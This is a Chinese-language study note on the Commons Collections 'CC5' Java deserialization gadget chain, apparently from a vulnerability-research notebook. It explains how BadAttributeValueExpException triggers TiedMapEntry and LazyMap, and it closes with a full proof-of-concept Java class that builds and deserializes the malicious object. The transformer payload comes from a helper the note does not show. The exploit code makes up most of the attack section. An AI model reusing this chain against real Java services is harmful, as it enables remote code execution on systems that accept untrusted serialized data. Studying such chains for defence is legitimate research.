---
title: "cc5"
slug: egul9z0qtg0gzd65
doc_id: 262363669
category: "漏洞研究"
path: "漏洞研究 / 组件 / cc链"
created: 2026-03-22 11:36
updated: 2026-03-22 12:11
words: 1825
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/egul9z0qtg0gzd65
---
cc5链非常简单，只是换了个方式来通过TiedMapEntry触发lazyMap.get而已

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774181150387-dd97c7f0-74e4-4b40-b8c4-3d98ab0a3832.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774181172786-d72c55ad-6472-4856-b900-037f0b080a96.png)

观察到<font style="color:#080808;background-color:#ffffff;">BadAttributeValueExpException和TiedMapEntry中都有toString方法，并且TiredMapEntry的toString方法会调用getValue方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774181243792-0005ac1d-738c-4f5f-91ed-dd12bc24d7e7.png)

进而触发lazyMap.get

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774181298163-8ebd7e64-9841-4b88-a123-4b6a50fb457f.png)

回到readObject方法中，我们可以看到<font style="color:#080808;background-color:#ffffff;">valObj由gf.get("val", null)获得，所以我们只需要让val赋值为TiredMapEntry，序列化BadAttributeValueExpException即可触发最终的恶意调用链</font>

<font style="color:#080808;background-color:#ffffff;"></font>

**<font style="color:#080808;background-color:#ffffff;">完整POC</font>**

```java
package moon5.fun.deser.cc5;

import moon5.fun.deser.Chains;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;
import moon5.fun.ccTest;

public class Cc5Test {

    public static void main(String[] args) throws Exception {

        ChainedTransformer chainedTransformer = Chains.getChains();
        HashMap<Object, Object> map1 = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map1, chainedTransformer);
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "test");

        BadAttributeValueExpException bavee = new BadAttributeValueExpException(null);
        Field valField = bavee.getClass().getDeclaredField("val");
        valField.setAccessible(true);
        valField.set(bavee, tiedMapEntry);
        String payload = ccTest.serial(bavee);
        ccTest.unserial(payload);



    }

}

```
